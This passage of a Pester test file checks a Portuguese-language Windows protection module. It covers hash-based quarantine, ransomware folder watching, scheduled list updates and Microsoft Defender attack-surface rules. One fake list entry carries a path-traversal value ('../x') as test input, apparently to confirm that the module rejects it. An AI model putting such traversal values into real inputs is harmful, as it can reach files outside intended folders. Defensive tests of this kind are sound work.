            foreach ($n in 'ruim.exe', 'bom.exe', 'livre.exe') { [IO.File]::WriteAllText("$d/$n", $n + ('x' * 600)) }; [IO.File]::WriteAllText("$d/outro.exe", 'outro-xx' + ('y' * 600))
            $script:livre = (Get-MDSha256 "$d/livre.exe").ToLower(); Mock Get-MDReleasedHash { $script:livre }; Mock Move-MDThreatWithCopy { 'Quarentena' }
            $l = @(foreach ($n in 'ruim.exe', 'bom.exe', 'livre.exe') { [pscustomobject]@{ Sha = (Get-MDSha256 "$d/$n"); Tamanho = (Get-Item "$d/$n").Length; Nome = $n; Maquina = 'SRV2' } }) + [pscustomobject]@{ Sha = '../x'; Tamanho = 900; Nome = 'x'; Maquina = 'y' }
            Save-MDVaccine -Itens $l -Marca 'm1' -Estado $e; (Get-MDVaccine).Id | Should -Be 'm1'; @((Get-MDVaccine).Lista.Values | ForEach-Object { $_ }).Count | Should -Be 3
            Invoke-MDVaccineSearch -Policy $pol -Estado $e -Raiz $d -Segundos 20
            Should -Invoke Move-MDThreatWithCopy -Times 1 -Exactly -ParameterFilter { $Caminho -like '*ruim.exe' }; Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Mensagem -match 'ruim' }
            $e.VacinaHora.N = 5; Invoke-MDVaccineFile -Caminho "$d/ruim.exe" -Policy $pol -Estado $e | Out-Null; Should -Invoke Move-MDThreatWithCopy -Times 1 -Exactly
            Save-MDVaccine -Itens $l -Marca 'm1' -Estado $e; $e.VacinaNova | Should -BeFalse; Save-MDVaccine -Itens @() -Marca 'm2' -Estado $e; (Get-MDVaccine).Lista.Count | Should -Be 0
        }
    }
    It '115: conta à Central só o confirmado, sem o restaurado, o pequeno e o Winthor' {
        InModuleScope MaisDetect.Protect {
            $i = { param($c, $s, $t = 900) [pscustomobject]@{ Sha = ($s * 64); Tamanho = $t; Caminho = $c; Quando = 5 } }; Mock Get-MDReleasedHash { 'b' * 64 }
            Mock Get-MDRemovedItem { & $i 'C:\Windows\Temp\wa.exe' 'a'; & $i 'C:\x\b.exe' 'b'; & $i 'C:\x\c.exe' 'c' 10; & $i 'C:\WinThor\PCSIS1.exe' 'd'; & $i 'C:\y\wa.exe' 'a' }
            $r = @(Get-MDOwnVaccine); $r.Count | Should -Be 1; $r[0].Nome | Should -Be 'wa.exe'
        }
    }
    It '116: roda por semana, tenta de novo se falhar e não repete enquanto roda' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; $d = Join-Path $env:MAISDETECT_HOME 'lim'; [void][IO.Directory]::CreateDirectory("$d/dados"); [IO.File]::WriteAllText("$d/Atualizar.ps1", ''); [IO.File]::WriteAllText("$d/dados/atualizado-em.txt", '2026-12-22'); Mock Join-Path { "$Path/$($ChildPath -replace '\\', '/')" }
            $script:cod = 1; Mock Start-MDFamilyProcess { $p = [pscustomobject]@{ HasExited = $true; ExitCode = $script:cod }; $p | Add-Member ScriptMethod Dispose { }; @{ P = $p; Inicio = (Get-Date); Erro = [pscustomobject]@{ Result = 'sem rede' } } }
            $t = [datetime]'2027-01-05'; $v = { param($q) Invoke-MDListUpdate -Policy $pol -Estado $e -Pasta $d -Agora $q }
            & $v $t; Should -Invoke Start-MDFamilyProcess -Times 0; & $v $t.AddHours(4); Should -Invoke Start-MDFamilyProcess -Times 1 -Exactly
            & $v $t.AddHours(5); (Get-MDResourceNote)[116] | Should -Match '22/12/2026.*falhou'; $e.Listas.Prox | Should -Be $t.AddHours(29); $script:cod = 0
            & $v $t.AddHours(30); & $v $t.AddHours(31); $e.Listas.Prox | Should -Be $t.AddHours(31).AddDays(7); Should -Invoke Start-MDFamilyProcess -Times 2 -Exactly
            $e2 = New-MDRuleState; Invoke-MDListUpdate -Policy $pol -Estado $e2 -Pasta $d -Agora $t.AddDays(2); $e2.Listas.Prox | Should -Be $t.AddHours(31).AddDays(7)
        }
    }
    It 'a vigia de arquivos inclui as pastas soltas na raiz do disco do Windows, sem as do sistema' {
        InModuleScope MaisDetect.Protect {
            $z = Join-Path $env:MAISDETECT_HOME 'raiz'; foreach ($n in 'Dados', 'inetpub', 'WinThor', 'Windows', 'Windows.old', 'Program Files', 'Program Files (x86)', 'ProgramData', 'Users', '$Recycle.Bin', 'PerfLogs') { [void][IO.Directory]::CreateDirectory("$z/$n") }
            $pol = Import-MDPolicy; Mock Get-CimInstance { [pscustomobject]@{ DeviceID = 'Q:' } }; Mock Test-MDCommand { $false }; $env:SystemDrive = '/nao-existe'
            (@(Get-MDSentinelFolder -Policy $pol -Raiz $z | ForEach-Object { [IO.Path]::GetFileName($_) } | Sort-Object) -join ',') | Should -Be 'Dados,inetpub,WinThor'
            $pol.Ransomware.VigiarTodosDiscos = $false; @(Get-MDSentinelFolder -Policy $pol -Raiz $z).Count | Should -Be 0; $env:SystemDrive = $null
        }
    }
    It '117: liga só onde o Defender é o ativo, respeita o que já existe e desfaz só as próprias' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; Mock Test-MDCommand { $true }; $script:m = 'Passive Mode'; $script:i = @('9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2'); $script:a = @(0)
            function Get-MpComputerStatus { } ; function Get-MpPreference { }; function Add-MpPreference { param($AttackSurfaceReductionRules_Ids, $AttackSurfaceReductionRules_Actions) }; function Remove-MpPreference { param($AttackSurfaceReductionRules_Ids) }
            Mock Get-MpComputerStatus { [pscustomobject]@{ AMRunningMode = $script:m; RealTimeProtectionEnabled = $true } }; Mock Get-MpPreference { [pscustomobject]@{ AttackSurfaceReductionRules_Ids = $script:i; AttackSurfaceReductionRules_Actions = $script:a } }; Mock Get-MDRegistryValue { [pscustomobject]@{ Existe = $false } }
            Mock Add-MpPreference { for ($k = 0; $k -lt $AttackSurfaceReductionRules_Ids.Count; $k++) { $script:i += $AttackSurfaceReductionRules_Ids[$k]; $script:a += $(if ($AttackSurfaceReductionRules_Actions[$k] -eq 'Enabled') { 1 } else { 2 }) } }; Mock Remove-MpPreference { }
            Invoke-MDDefenderExtra -Policy $pol -Estado $e; Should -Invoke Add-MpPreference -Times 0; (Get-MDResourceNote)[117] | Should -Match 'Sem efeito'
            $script:m = 'Normal'; $e['ProxAsr'] = $null; Invoke-MDDefenderExtra -Policy $pol -Estado $e; Should -Invoke Add-MpPreference -Times 1 -Exactly; $script:i.Count | Should -Be $script:MDAsr.Count; $script:a[0] | Should -Be 0
            $e['ProxAsr'] = $null; Invoke-MDDefenderExtra -Policy $pol -Estado $e; Should -Invoke Add-MpPreference -Times 1 -Exactly
            Invoke-MDDefenderExtra -Policy $pol -Estado $e -Remover; Should -Invoke Remove-MpPreference -Times 1 -Exactly -ParameterFilter { @($AttackSurfaceReductionRules_Ids).Count -eq ($script:MDAsr.Count - 1) -and $AttackSurfaceReductionRules_Ids -notcontains '9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2' }
        }
    }
}
